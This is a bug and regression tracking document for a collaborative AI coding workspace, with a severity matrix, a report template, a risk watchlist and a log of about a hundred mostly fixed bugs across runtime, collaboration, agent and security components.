# BUG & REGRESSION TRACKER â€” Collaborative AI Vibe-Coding Workspace

**Target Document:** `docs/bugs.md`  
**Role:** Senior QA Engineer & Engineering Manager  
**Specification Baseline:** Approved `PRD.md`, `TRD.md`, `Architecture.md`, `implementation.md`, `task.md`, and `testing.md`  
**Core Purpose:** Provide a living bug tracking framework, triage pipeline, severity matrix, standardized issue reporting template, risk watchlists, and regression verification rules.

---

## 1. BUG SEVERITY MATRIX

Bug severity is classified based on functional impact, user data risk, security boundary breaches, and operational disruption.

| Severity | Level        | Impact Criteria                                                                                                                                         | Target SLA (Response / Resolution)                              |
| -------- | ------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------- |
| **S0**   | **Critical** | System outage, CRDT document corruption, unauthorized workspace access, arbitrary command injection escape, host Docker compromise, secret key leakage. | **Response:** < 1 hour<br/>**Fix Target:** < 24 hours           |
| **S1**   | **High**     | Core functionality broken (e.g. agent repair loop crash, Git worktree corruption, WebSocket sync drop without reconnect, local runtime disconnect).     | **Response:** < 4 hours<br/>**Fix Target:** < 48 hours          |
| **S2**   | **Medium**   | Non-blocking feature failure (e.g. diff viewer syntax highlight error, context engine sub-optimal ranking, terminal log streaming truncation).          | **Response:** < 24 hours<br/>**Fix Target:** < 1 week           |
| **S3**   | **Low**      | Minor edge-case bug with straightforward workaround (e.g. tooltip rendering delay, non-critical toast toast timing issue).                              | **Response:** < 48 hours<br/>**Fix Target:** Next release cycle |
| **S4**   | **Cosmetic** | Visual defects, alignment flaws, minor typos, UI glassmorphic glow padding adjustments.                                                                 | **Response:** Best effort<br/>**Fix Target:** Backlog priority  |

---

## 2. BUG LIFECYCLE & STATUS DEFINITIONS

Every reported issue transitions through a formal state lifecycle:

```mermaid
flowchart TD
    Reported[Issue Reported] --> OPEN[OPEN]
    OPEN --> INVESTIGATING[INVESTIGATING]
    INVESTIGATING -->|Not Reprod / Duplicate| WONT_FIX[WONT_FIX / DUPLICATE]
    INVESTIGATING -->|Reproduced & Validated| CONFIRMED[CONFIRMED]
    CONFIRMED --> IN_PROGRESS[IN_PROGRESS]
    IN_PROGRESS --> FIXED[FIXED]
    FIXED --> VERIFIED[VERIFIED]
    VERIFIED --> Closed[CLOSED]
    VERIFIED -->|Regression Detected| REOPENED[REOPENED]
    REOPENED --> IN_PROGRESS
```

- **`OPEN`:** Newly submitted issue awaiting triage.
- **`INVESTIGATING`:** QA/Engineer reproducing issue and analyzing root cause.
- **`CONFIRMED`:** Bug reproduced consistently and prioritized for fix.
- **`IN_PROGRESS`:** Active development work in progress to fix issue.
- **`FIXED`:** Pull request merged into `main` branch containing fix.
- **`VERIFIED`:** QA verified fix passes regression test suite in test environment.
- **`REOPENED`:** Verification failed or regression detected post-fix.
- **`WONT_FIX`:** Intended behavior, out-of-scope, or low priority tradeoff.
- **`DUPLICATE`:** Issue duplicates an existing logged bug tracker entry.

---

## 3. STANDARDIZED BUG REPORT TEMPLATE

All issues logged to the tracker MUST use the following markdown template:

````markdown
## BUG-000 â€” Short descriptive bug title

Status: OPEN
Severity: S2
Component: Collaboration
Found in: v0.1.0
Reported: YYYY-MM-DD
Related Task: TASK-XXX

### Summary

Clear 2-3 sentence description of the bug and its functional impact.

### Environment

- **Browser/OS:** Chrome 125 / Windows 11
- **Deployment:** Cloudflare Worker Staging / Local Docker Runtime
- **Node/pnpm Version:** Node v22.2.0 / pnpm v9.1.0

### Steps to Reproduce

1. Open workspace with two browser sessions (User A and User B).
2. User A opens file `src/App.tsx`.
3. User B disconnects network connection while typing.
4. User A edits lines 10-15.
5. User B reconnects network.

### Expected

User B receives Yjs missing delta vector update and document converges smoothly without text corruption.

### Actual

User B's Monaco editor model experiences line offset mismatch resulting in duplicate line insertions.

### Logs

```text
[ERROR] 14:22:01.405 [WorkspaceRoom] Yjs state vector mismatch for client_cli_88192
[WARN]  14:22:01.410 [YjsMonacoBinding] Text model transaction rejected: IndexOutOfBoundsException
```
````

### Screenshots

_(Attach visual screenshots or terminal recordings if applicable)_

### Root Cause

_(To be populated during INVESTIGATING phase)_

### Fix

_(To be populated during IN_PROGRESS / FIXED phase detailing PR diff)_

### Regression Test

_(Path to automated test file validating fix, e.g. `tests/collaboration/bug-000-reconnect.test.ts`)_

### Verification

_(QA sign-off date, environment, and verification build commit SHA)_

### Notes

Any additional context, edge case observations, or related tickets.

````

---

## 4. BUG CATEGORIES

To enable structured tracking and domain-specific ownership, bugs are categorized into one of 17 subsystem domains:

- **`Frontend`:** React UI components, Monaco editor mount, layout CSS grids, toast notifications.
- **`Backend`:** Cloudflare Worker Hono API routes, HTTP response formatting, RBAC checks.
- **`Database`:** PostgreSQL schema constraints, migrations, Supabase query transactions.
- **`Authentication`:** Supabase Auth SDK, JWT signature validation, cookie management.
- **`Authorization`:** Member role permissions (`owner`, `editor`, `viewer`), policy checks.
- **`Collaboration`:** Yjs CRDT operations, awareness cursors, selection highlights, document state vectors.
- **`WebSocket`:** Envelope protocol, socket handshake, ping/pong heartbeats, reconnection backoff.
- **`Runtime`:** Local Node.js execution daemon, pairing server, reverse WS channel.
- **`Docker`:** Container creation, capability dropping (`--cap-drop=ALL`), resource quotas, volume mounts.
- **`Git`:** Git CLI execution, branch creation, commit history, worktree lifecycle, diff parsing.
- **`AI`:** `AIProvider` abstractions, Ollama streaming, mock providers, token response parsing.
- **`Agent`:** `AgentOrchestrator`, `AgentStateMachine`, tool execution registry, repair loop iterations.
- **`Context`:** Lexical indexer, AST symbol extractor, stack trace parser, token budgeting.
- **`Preview`:** Live preview port discovery, container proxying, dev server lifecycle.
- **`Security`:** Path traversal guards, command policy allowlists, secret redactors, SSRF checks.
- **`Performance`:** High CRDT sync latency, browser memory leaks, slow context retrieval.
- **`Deployment`:** Cloudflare Wrangler configuration, GitHub Actions CI workflows, migration runners.

---

## 5. ROOT-CAUSE CATEGORIES

When a bug fix is submitted, the engineer must assign one primary root-cause category:

- **`Logic`:** Algorithm flaw, incorrect condition check, or invalid business rule logic.
- **`Concurrency`:** Race conditions, thread/event loop lockups, CRDT timing mismatches.
- **`State`:** Unhandled state machine transition, stale React/Zustand state, un-disposed Monaco models.
- **`Network`:** Socket drops, packet latency, unhandled HTTP status codes, CORS issues.
- **`Data`:** Missing database migrations, null constraint violations, Zod parsing mismatch.
- **`Security`:** Un-sanitized inputs, missing permission check, path traversal escape.
- **`Configuration`:** Environment variable missing, invalid Docker runtime flag, incorrect `wrangler.toml` binding.
- **`Dependency`:** Third-party package bug or breaking API change in external library.
- **`Infrastructure`:** Cloudflare Edge worker limits, Supabase connection pool exhaustion, Docker Engine daemon crash.
- **`AI Behavior`:** LLM hallucinated tool arguments, prompt context overflow, non-deterministic output format.
- **`Human Error`:** Typo, invalid manual deployment step, broken test assertion setup.

---

## 6. REGRESSION TEST MANDATE

> **CRITICAL POLICY:** Every resolved **S0 (Critical)** or **S1 (High)** bug MUST produce an automated, repeatable regression test in the test suite prior to QA sign-off and closure.

- **Unit/Integration Regressions:** Added to `tests/regressions/bug-XXX.test.ts`.
- **Collaboration Regressions:** Added to `tests/collaboration/regressions/bug-XXX-sync.test.ts`.
- **Security Regressions:** Added to `tests/security/regressions/bug-XXX-security.test.ts`.

A pull request fixing an S0/S1 bug WITHOUT a corresponding regression test will be blocked from merging during code review.

---

## 7. INITIAL RISK WATCHLIST

The following architectural risk areas are flagged for proactive QA investigation.
*(Note: These are categorized strictly as **Risk / Watch Items** â€” not confirmed bugs).*

```markdown
### WATCH-001 â€” High-Frequency Concurrent Keystroke Reconnection Race

Component: Collaboration
Risk Area: Yjs State Vector Synchronization
Description: Under high-latency network jitter, a client reconnecting while rapidly typing may transmit an outdated state vector, potentially triggering temporary Monaco model content flicker before convergence.
Mitigation Plan: Add integration test simulating 50ms packet jitter during Yjs state vector exchange (`tests/collaboration/reconnect-race.test.ts`).
````

```markdown
### WATCH-002 â€” Orphan Agent Git Worktree Directories

Component: Git / Agent  
Risk Area: Local Runtime Disk Usage  
Description: If local runtime daemon is killed abruptly (`SIGKILL`) while an agent task is executing inside `/tmp/worktree-task-xxx`, temporary git worktree directories may remain on host disk.  
Mitigation Plan: Implement startup directory cleanup scanner in runtime daemon pruning orphaned `/tmp/worktree-*` directories older than 1 hour.
```

```markdown
### WATCH-003 â€” Container Child Process Tree Leaks

Component: Docker / Runtime  
Risk Area: Host Process Management  
Description: Long-running background processes spawned inside sandbox containers (e.g. `npm run dev`) may fail to catch `SIGTERM` when workspace is stopped, leaving orphan background tasks.  
Mitigation Plan: Ensure Docker container launch uses `--init` or Tini init process wrapper to reap orphan child processes.
```

```markdown
### WATCH-004 â€” Three-Way Git Patch Conflict after Concurrent Human Edits

Component: Change Sets  
Risk Area: Human + AI Conflict Resolution  
Description: If human edits lines adjacent to an agent's worktree patch while agent execution is in progress, patch application may fail with conflict markers.  
Mitigation Plan: Enforce strict `git apply --check` validation prior to applying patches; surface clear "Conflict Requires Review" warning in UI.
```

```markdown
### WATCH-005 â€” Context Engine Token Budget Inflation on Minified Code

Component: Context  
Risk Area: AI Prompt Context  
Description: Ingesting minified single-line JavaScript files (e.g., vendor bundles) into context engine may exceed per-file line slicing limits and dominate token budget.  
Mitigation Plan: Add file size and line length filters in `ContextRetriever` excluding minified bundles (`*.min.js`, lines > 1000 chars).
```

```markdown
### WATCH-006 â€” Terminal PTY Output Buffer Overflow

Component: Runtime / Terminal  
Risk Area: Browser UI Performance  
Description: Fast-printing container commands (e.g. `yes` or verbose build logs) may flood WebSocket channel with thousands of chunks per second, causing UI main thread lag.  
Mitigation Plan: Implement sliding window output throttle in `ProcessManager` capping stdout stream to max 1 MiB/minute per process.
```

```markdown
### WATCH-007 â€” Live Preview Proxy SSRF Boundary Bypass via Container Loopback

Component: Security / Preview  
Risk Area: Network Isolation  
Description: A malicious container process might attempt to redirect dev server proxy traffic to host loopback interfaces (`127.0.0.1:2375` Docker daemon).  
Mitigation Plan: Validate preview proxy destination IP strictly against container network bridge IP subnet, rejecting host loopback destinations.
```

```markdown
### WATCH-008 â€” Durable Object Memory Footprint during Long-Lived Rooms

Component: Collaboration / Durable Objects  
Risk Area: Cloudflare Edge Memory Limits  
Description: Long-lived collaboration rooms retaining large binary Yjs update histories in memory may approach Cloudflare Durable Object 128 MB RAM limits.  
Mitigation Plan: Trigger periodic Y.Doc snapshot compaction in `WorkspaceRoom` DO, clearing granular operation vectors into compressed document state snapshots.
```

---

## 8. BUG TRIAGE & RESOLUTION WORKFLOW

The engineering team follows a systematic 8-step bug resolution pipeline:

```mermaid
flowchart LR
    Step1[1. Detection<br/>Log Issue] --> Step2[2. Reproduction<br/>Isolate Steps]
    Step2 --> Step3[3. Severity<br/>Assign S0-S4]
    Step3 --> Step4[4. Root Cause<br/>Identify Category]
    Step4 --> Step5[5. Fix<br/>Submit PR]
    Step5 --> Step6[6. Regression<br/>Add Test]
    Step6 --> Step7[7. Verification<br/>QA Sign-off]
    Step7 --> Step8[8. Close<br/>Archive Issue]
```

1. **Detection:** Issue logged by engineer, automated test run, or user report.
2. **Reproduction:** QA/Engineer isolates minimal reproducible example steps.
3. **Severity:** Assign severity level (`S0` through `S4`) based on impact matrix.
4. **Root Cause:** Investigate code and assign root-cause category.
5. **Fix:** Developer creates feature branch `fix/bug-xxx`, implements code fix, and submits PR.
6. **Regression Test:** Developer adds automated test case proving bug fix.
7. **Verification:** QA verifies fix passes automated regression suite in staging environment.
8. **Close:** Bug status updated to `VERIFIED` and issue closed.

---

## 9. BUG METRICS & HEALTH DASHBOARD

The quality engineering manager monitors basic bug health metrics per release cycle:

### Primary Quality Metrics

- **Total Open Bugs:** Count of active issues in `OPEN`, `INVESTIGATING`, `CONFIRMED`, or `IN_PROGRESS` status.
- **Bugs by Severity:** Breakdown of open issues across `S0`, `S1`, `S2`, `S3`, and `S4`.
- **Security Bugs:** Count of open security-related issues (`Security` component).
- **Regression Count:** Number of bugs caught by automated CI test suites prior to production merge.
- **Reopened Rate:** Percentage of bugs where status transitioned `FIXED` â†’ `REOPENED` (Target: < 5%).
- **Average Resolution Time (MTTR):** Time from `OPEN` to `VERIFIED` (Target: S0 < 24h, S1 < 48h, S2 < 7 days).

---

## 10. CURRENT ACTIVE BUG LOG

| Bug ID      | Title                                                                                                                                       | Severity | Component                                  | Status                              | Reported   | Related Task                                                          |
| ----------- | ------------------------------------------------------------------------------------------------------------------------------------------- | -------- | ------------------------------------------ | ----------------------------------- | ---------- | --------------------------------------------------------------------- |
| **BUG-001** | `pathPolicy.test.ts` tests hardcode POSIX paths as expected values, failing on Windows                                                      | S3       | Security / Testing                         | **FIXED**                           | 2026-09-23 | TASK-038                                                              |
| **BUG-002** | `run_command` / `run_tests` tools use `child_process.exec` (shell form), allowing shell metacharacter injection via args after policy check | S1       | Security / Agent                           | **FIXED**                           | 2026-09-23 | TASK-038                                                              |
| **BUG-003** | WebSocket collaboration room connection fails: JWT algorithm mismatch (HS256 vs ES256) + WS route behind authMiddleware                     | S1       | Collaboration / WebSocket / Authentication | **FIXED**                           | 2026-09-23 | TASK-038                                                              |
| **BUG-004** | Program run button is not working: unwired onRunProject and missing exec API                                                                | S2       | Frontend / Runtime                         | **FIXED**                           | 2026-09-23 | None                                                                  |
| **BUG-005** | Editor code vanishes on refresh: Yjs collaboration binding overwrites document before remote sync                                           | S1       | Collaboration / Frontend                   | **FIXED**                           | 2026-09-24 | None                                                                  |
| **BUG-006** | Orphan background tasks leaking and causing terminal lag upon project close                                                                 | S2       | Docker / Runtime                           | **FIXED**                           | 2026-09-27 | None                                                                  |
| **BUG-007** | Project disappears when returning to dashboard: Projects API fetch missing Authorization header                                             | S2       | Frontend / Authentication                  | **FIXED**                           | 2026-09-28 | None                                                                  |
| **BUG-008** | Code executes without output when running user scripts via terminal                                                                         | S2       | Frontend / Runtime                         | **FIXED**                           | 2026-09-28 | None                                                                  |
| **BUG-009** | Stale closure in `handleMount` saves active file content to previously opened file tab                                                      | S1       | Frontend / Editor                          | **FIXED**                           | 2026-11-19 | None                                                                  |
| **BUG-010** | Missing `synced` and `workspaceId` in `useCollaboration.ts` dependency array leaves editor unbound on page refresh                          | S1       | Collaboration / Frontend                   | **FIXED**                           | 2026-11-19 | None                                                                  |
| **BUG-011** | Windows binary execution failure on `./main.exe` in `AppLayout.tsx`                                                                         | S3       | Frontend / Runtime                         | **FIXED**                           | 2026-11-19 | None                                                                  |
| **BUG-012** | Workspace playground hangs on load with offline credentials or stopped runtime                                                              | S2       | Frontend / Auth                            | **FIXED**                           | 2026-11-20 | None                                                                  |
| **BUG-013** | Projects not displaying on dashboard when remote tables unmigrated or offline                                                               | S2       | Frontend / API Service                     | **FIXED**                           | 2026-11-21 | None                                                                  |
| **BUG-014** | Hardcoded React template in editor and file deletion state bugs                                                                             | S2       | Frontend / Runtime Server                  | **FIXED**                           | 2026-11-21 | None                                                                  |
| **BUG-015** | Agent tool JSON schemas serialized as empty `{ type: 'object', properties: {} }` under `zod@^3.25.76`                                       | S1       | Agent Tools / Model Orchestration          | **FIXED**                           | 2026-11-26 | `packages/agent/tests/toolRegistry.test.ts`, `orchestrator.test.ts`   |
| **BUG-016** | Unvalidated `X-Workspace-Id` path traversal and global `WORKSPACE_ROOT` race in pairing server                                              | S0       | Runtime Server / Agent Tools               | **FIXED**                           | 2026-11-26 | `apps/runtime/tests/pairing.test.ts`                                  |
| **BUG-017** | Missing symlink escape resolution in `assertWorkspacePath` & uncovered barrel failing `test:coverage` at 75%                                | S1       | Security Policy / Test Gate                | **FIXED**                           | 2026-11-26 | `packages/security/tests/pathPolicy.test.ts`, `index.test.ts`         |
| **BUG-018** | Runtime HTTP API allows wildcard CORS (`*`) without auth and executes commands on host bypassing `DockerManager`/`ProcessManager`           | S0       | Runtime Server / Security                  | **FIXED**                           | 2026-11-26 | `TASK-055` (`tests/security/regressions/bug-018-security.test.ts`)    |
| **BUG-019** | Worker `/api/v1/git/*` and `/changesets/*` routes are stubs, `ProjectsPage` drops `repoUrl`, and worktree 3-way patch manager is unwired    | S1       | API Worker / Git / Runtime                 | **FIXED**                           | 2026-11-27 | `TASK-057`                                                            |
| **BUG-020** | Missing workspace/project membership RBAC checks on `workspaceWs.ts` and `agentHistory.ts`, plus in-memory-only `auditService.ts`           | S1       | API Worker / AuthZ / Audit                 | **FIXED**                           | —          | `TASK-056`                                                            |
| **BUG-021** | `tests/e2e/workspace.spec.ts` (`TASK-040`) contains only commented-out workflow steps and `expect(true).toBe(true)` placeholders            | S2       | QA / Playwright E2E                        | **FIXED**                           | 2026-11-30 | `TASK-059` (`tests/e2e/workspace.spec.ts`, `tests/e2e/tsconfig.json`) |
| **BUG-022** | Change-set acceptance reported success without an applied patch                                                                             | S1       | API Worker / Runtime                       | **FIXED**                           | 2026-12-01 | TASK-060                                                              |
| **BUG-023** | Opening a project could create a workspace after an unsuccessful list request                                                               | S1       | Frontend / Projects                        | **FIXED**                           | 2026-12-16 | None                                                                  |
| **BUG-024** | Dashboard project cache carries data across accounts on a shared browser                                                                    | S1       | Frontend / Privacy                         | **FIXED**                           | 2026-12-22 | Task 12, Task 13                                                      |
| **BUG-025** | Previously paired runtime grant retained access after a membership downgrade                                                                | S1       | API Worker / Runtime / AuthZ               | **FIXED**                           | 2026-12-22 | Task 13                                                               |
| **BUG-026** | An already-open collaboration socket retains its former editing role, or access after removal                                               | S1       | API Worker / Collaboration / AuthZ         | **VERIFIED ON STAGING**             | 2026-12-22 | TASK-064. Limit: outage tested locally                                |
| **BUG-027** | Database and authentication outages are reported as access denials, missing records or empty lists                                          | S1       | API Worker / Runtime / AuthZ               | **FIXED**                           | 2026-12-23 | TASK-063                                                              |
| **BUG-028** | Uppercase and lowercase forms of one workspace UUID open separate rooms and documents                                                       | S1       | API Worker / Collaboration                 | **FIXED**                           | 2026-12-23 | TASK-063                                                              |
| **BUG-029** | Room documents above the hosted Durable Object value limit stop being saved, with only a server log                                         | S1       | API Worker / Collaboration / Storage       | **VERIFIED ON STAGING**             | 2026-12-23 | TASK-063                                                              |
| **BUG-030** | The Worker reports success for database writes that failed                                                                                  | S1       | API Worker / Agent history / Workspaces    | **VERIFIED ON STAGING**             | 2026-12-23 | TASK-068                                                              |
| **BUG-031** | CI fails on `main` because Git fixtures need a global Git identity                                                                          | S2       | CI / packages/git tests                    | **FIXED**                           | 2026-12-23 | TASK-065                                                              |
| **BUG-032** | Pairing a second member's runtime disconnects the first and can receive the first member's Git and changeset requests                       | S1       | API Worker / Runtime                       | **FIXED**                           | 2026-12-23 | TASK-065                                                              |
| **BUG-033** | A Worker without a working database serves from memory and reports healthy                                                                  | S1       | API Worker                                 | **FIXED**                           | 2026-12-23 | TASK-065                                                              |
| **BUG-034** | Migrations fail or lock the Worker out on a new Supabase project                                                                            | S1       | Database                                   | **FIXED**                           | 2026-12-23 | TASK-065                                                              |
| **BUG-035** | Deployment, migration and hosted-test commands reach production or development by default                                                   | S1       | Scripts / CI                               | **FIXED**                           | 2026-12-23 | TASK-065                                                              |
| **BUG-036** | Other sites can embed the web app in a frame                                                                                                | S3       | Web hosting                                | **VERIFIED ON STAGING**             | 2026-12-23 | TASK-066                                                              |
| **BUG-037** | The website cannot save the status of an agent task, because the Worker does not allow `PATCH` from it                                      | S2       | API Worker / CORS                          | **VERIFIED ON STAGING**             | 2026-12-23 | TASK-067                                                              |
| **BUG-038** | A collaboration room does not answer a client that closes its connection                                                                    | S3       | API Worker / Collaboration                 | **VERIFIED ON STAGING**             | 2026-12-23 | TASK-067                                                              |
| **BUG-039** | Code in the sandbox can run a program on the host through Git settings, hooks and filters                                                   | S0       | Runtime / Git                              | **VERIFIED ON STAGING**             | 2026-12-23 | TASK-062, before part 3                                               |
| **BUG-040** | A runtime stops reconnecting after one failed attempt                                                                                       | S1       | Runtime                                    | **VERIFIED ON STAGING**             | 2026-12-23 | Found in the test reliability work                                    |
| **BUG-041** | A stopped or timed-out command leaves its child processes running in the sandbox                                                            | S2       | Runtime / Processes                        | **VERIFIED ON STAGING**             | 2026-12-24 | Found in the live tests of TASK-062                                   |
| **BUG-042** | The approval card can hide the script that a command really starts                                                                          | S1       | Runtime / API Worker / Agent approval      | **VERIFIED ON STAGING**             | 2026-12-24 | Found in the review of the Zod upgrade                                |
| **BUG-043** | On Linux, a workspace terminal cannot change the files of the project                                                                       | S2       | Runtime / Docker                           | **VERIFIED ON LINUX IN CI**         | 2026-12-24 | Found by the first Docker tests in CI                                 |
| **BUG-044** | A stopped or timed-out command can be reported as if it ended by itself                                                                     | S2       | Runtime / Processes                        | **VERIFIED ON STAGING**             | 2026-12-24 | Found by an unstable Docker test in CI                                |
| **BUG-045** | The hosted tests cannot reach the local runtime                                                                                             | S2       | Tests / Staging                            | **VERIFIED ON STAGING**             | 2026-12-24 | Found in gate 5. The product is not affected. Blocks gate 6           |
| **BUG-046** | A computer with a slightly slow clock cannot pair                                                                                           | S2       | Runtime / Pairing                          | **VERIFIED ON STAGING**             | 2026-12-24 | Found by the hosted tests. Pairing works on staging since `000f2e7`   |
| **BUG-047** | A hosted test expects the former answer to a repeated approval                                                                              | S3       | Tests / Staging                            | **VERIFIED ON STAGING**             | 2026-12-24 | Found by the hosted tests. The product is not affected. Blocks gate 6 |
| **BUG-048** | An unfinished AI answer is reported as a completed task                                                                                     | S2       | Agent                                      | **VERIFIED ON STAGING**             | 2026-12-25 | Found by reading the failure handling, with Gemini's documentation    |
| **BUG-049** | Two people can end up in different workspaces of one project                                                                                | S1       | API Worker / Dashboard                     | **VERIFIED ON STAGING**             | 2026-12-25 | Found while following an open remark in BUG-023                       |
| **BUG-050** | An editor does not see files that only other people have                                                                                    | S2       | Web / Explorer                             | **VERIFIED ON STAGING**             | 2026-12-25 | Found while preparing gate 7 with two people                          |
| **BUG-051** | The site does not say why files, access or agent commands are missing                                                                       | S2       | Web / Explorer, Runtime / Agent            | **VERIFIED ON STAGING**             | 2026-12-26 | Found while preparing gate 7 with two people                          |
| **BUG-052** | The site shows a connected runtime after its pairing has ended                                                                              | S3       | Web / Runtime                              | **VERIFIED ON STAGING**             | 2026-12-26 | Found in gate 7                                                       |
| **BUG-053** | A cancelled command is saved as failed                                                                                                      | S3       | Runtime / Agent approval                   | **VERIFIED ON STAGING**             | 2026-12-26 | Found in gate 7                                                       |
| **BUG-054** | A person who is alone in a room is disconnected and connected again about every 33 seconds                                                  | S2       | API Worker / Collaboration                 | **VERIFIED ON STAGING**             | 2026-12-26 | Found in gate 7                                                       |
| **BUG-055** | The runtime of a removed member stops without saying why                                                                                    | S3       | Runtime                                    | **VERIFIED ON STAGING**             | 2026-12-26 | Found in gate 7                                                       |
| **BUG-056** | A forgotten tab asks its room all night                                                                                                     | S2       | Web / Collaboration                        | **FIXED LOCALLY — STAGING PENDING** | 2026-12-26 | Found in the usage of staging                                         |
| **BUG-058** | The local runtime does not handle every invalid request                                                                                     | S1       | Runtime                                    | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-059** | Saving a large file can damage characters of other languages                                                                                | S1       | Runtime                                    | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-060** | "New file" with an existing name empties that file                                                                                          | S1       | Runtime / Explorer                         | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-061** | The local runtime does not check every file request                                                                                         | S2       | Runtime                                    | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-062** | Command output is kept in memory without a limit                                                                                            | S2       | Runtime                                    | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-063** | Terminal output is not cleaned completely                                                                                                   | S1       | Runtime / Security                         | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-064** | A failed repair reports an internal error instead of the test result                                                                        | S2       | Agent                                      | **FIXED LOCALLY — STAGING PENDING** | 2026-12-27 | Internal review                                                       |
| **BUG-065** | Accepting a part of a change fails for files with CRLF line ends                                                                            | S2       | Git / Review                               | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-066** | Two people who open a new file together can double its text                                                                                 | S2       | Collaboration                              | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-067** | The agent history can use up the storage for unsaved text                                                                                   | S2       | Web                                        | **FIXED LOCALLY — STAGING PENDING** | 2026-12-27 | Internal review                                                       |
| **BUG-068** | Run fails for C and C++ on Windows                                                                                                          | S2       | Web / Terminal                             | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-069** | Sandboxes can be created twice and are left behind                                                                                          | S2       | Runtime / Docker                           | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-070** | Run goes on with old code after a failed save                                                                                               | S2       | Web / Terminal                             | **FIXED LOCALLY — STAGING PENDING** | 2026-12-27 | Internal review                                                       |
| **BUG-071** | The list of agent tasks has no limit and reads every patch                                                                                  | S2       | API Worker                                 | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-072** | Disconnecting GitHub reports success after a database error                                                                                 | S3       | API Worker                                 | **FIXED LOCALLY — STAGING PENDING** | 2026-12-27 | Internal review                                                       |
| **BUG-073** | A command can outlive a page that closed while it started                                                                                   | S3       | Runtime                                    | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-074** | Avatars show one initial instead of two                                                                                                     | S4       | Web                                        | **FIXED LOCALLY — STAGING PENDING** | 2026-12-27 | Internal review                                                       |
| **BUG-075** | The sign-in spinner does not turn                                                                                                           | S4       | Web                                        | **FIXED — VERIFIED ON STAGING**     | 2026-12-27 | Internal review                                                       |
| **BUG-076** | A failed sign-out shows nothing                                                                                                             | S3       | Web                                        | **FIXED LOCALLY — STAGING PENDING** | 2026-12-27 | Internal review                                                       |
| **BUG-077** | Large projects may not list their files                                                                                                     | S3       | Web / Explorer                             | **FIXED LOCALLY — STAGING PENDING** | 2026-12-27 | Internal review                                                       |
| **BUG-078** | Joining twice at the same time may answer 500                                                                                               | S3       | API Worker                                 | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-079** | Tool arguments that cannot be read stop an Ollama run                                                                                       | S3       | Agent                                      | **FIXED LOCALLY — STAGING PENDING** | 2026-12-27 | Internal review                                                       |
| **BUG-080** | A room saves again when a browser repeats what it already knows                                                                             | S3       | API Worker / Collaboration                 | **FIXED LOCALLY — STAGING PENDING** | 2026-12-27 | Internal review                                                       |
| **BUG-081** | The API accepts more ways to sign in than it needs                                                                                          | S3       | API Worker / Security                      | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-082** | The terminal of the page grows without a limit                                                                                              | S3       | Web / Terminal                             | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-083** | The agent cannot create a file in a new folder                                                                                              | S2       | Agent                                      | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-084** | A repair sees the files from before the agent's changes                                                                                     | S2       | Agent                                      | **FIXED LOCALLY — STAGING PENDING** | 2026-12-27 | Internal review                                                       |
| **BUG-085** | The sign-in page downloads the whole code editor                                                                                            | S3       | Web                                        | **FIXED — VERIFIED ON STAGING**     | 2026-12-27 | Internal review                                                       |
| **BUG-086** | The logs of the hosted Workers keep whole request addresses                                                                                 | S3       | Operations                                 | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-087** | Stopping a command while it starts can end the runtime                                                                                      | S3       | Runtime                                    | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-088** | A person cannot use the site if somebody else had their e-mail address before                                                               | S2       | API Worker                                 | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-089** | Collaboration codes are short                                                                                                               | S3       | API Worker                                 | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-090** | Edits land in the wrong place if two people have different line endings                                                                     | S1       | Collaboration                              | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-091** | Run of a TypeScript file waits over a minute and fails                                                                                      | S2       | Web / Terminal                             | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-092** | A refused command shows only an internal code                                                                                               | S3       | Web / Terminal                             | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-093** | A busy room delivers text late                                                                                                              | S2       | API Worker / Collaboration                 | **VERIFIED ON STAGING**             | 2026-12-27 | Internal review                                                       |
| **BUG-094** | The runtime sends its token in the address                                                                                                  | S3       | Runtime / Security                         | **FIXED LOCALLY — STAGING PENDING** | 2026-12-27 | Internal review                                                       |
| **BUG-095** | An older file list can replace a newer one                                                                                                  | S3       | Web / Explorer                             | **FIXED LOCALLY — STAGING PENDING** | 2026-12-27 | Internal review                                                       |
| **BUG-096** | A missing test tool costs over a minute and starts a repair                                                                                 | S2       | Runtime / Agent                            | **FIXED LOCALLY — STAGING PENDING** | 2026-12-27 | Internal review                                                       |
| **BUG-097** | Some failed test runs give the agent no reason                                                                                              | S3       | Runtime / Agent                            | **FIXED LOCALLY — STAGING PENDING** | 2026-12-27 | Internal review                                                       |
| **BUG-098** | The notice about too much output is repeated                                                                                                | S4       | Runtime / Terminal                         | **VERIFIED ON STAGING**             | 2026-12-28 | Check by hand on staging                                              |
| **BUG-099** | The runtime is shown as disconnected on a slow connection                                                                                   | S2       | Web / Runtime                              | **VERIFIED ON STAGING**             | 2026-12-28 | Seen by the owner on staging                                          |
| **BUG-100** | A removed person reads that the file is not shared                                                                                          | S4       | Web / Editor                               | **FIXED LOCALLY — STAGING PENDING** | 2026-12-29 | Check by hand on staging                                              |
